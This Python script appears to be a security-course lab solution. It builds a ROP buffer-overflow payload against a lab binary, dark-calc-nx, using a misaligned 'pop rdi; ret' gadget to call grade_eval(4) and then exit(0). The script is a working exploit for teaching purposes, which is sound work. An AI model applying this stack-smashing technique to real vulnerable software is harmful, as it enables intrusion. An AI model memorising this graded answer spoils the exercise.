#!/usr/bin/env python3
"""Task 3: ROP payload for attack/dark-calc-nx (NX on, stack ASLR on).

The binary is non-PIE, so gadgets in .text have fixed addresses.  We use a
misaligned `pop rdi; ret` formed by the bytes `41 5f c3` in __libc_csu_init:
    0x401a32: 41 5f     pop r15
    0x401a34: c3        ret
so 0x401a33 starts `5f c3` = pop rdi; ret.

Chain (input buffer at rbp-0x10, saved rbp at +16, saved rip at +24):
    ret gadget (0x401a34)   -> 16-byte stack alignment
    pop rdi; ret (0x401a33)
    4
    grade_eval (0x401978)   -> prints "Hope A will be your grade!"
    pop rdi; ret (0x401a33)
    0
    exit@plt (0x4016e0)     -> exit(0)
"""
import struct
import sys

RET = 0x401A34
POP_RDI = 0x401A33
GRADE_EVAL = 0x401978
EXIT_PLT = 0x4016E0

payload = b"A" * 24
payload += struct.pack("<Q", RET)
payload += struct.pack("<Q", POP_RDI)
payload += struct.pack("<Q", 4)
payload += struct.pack("<Q", GRADE_EVAL)
payload += struct.pack("<Q", POP_RDI)
payload += struct.pack("<Q", 0)
payload += struct.pack("<Q", EXIT_PLT)
payload += b"\n"

sys.stdout.buffer.write(payload)
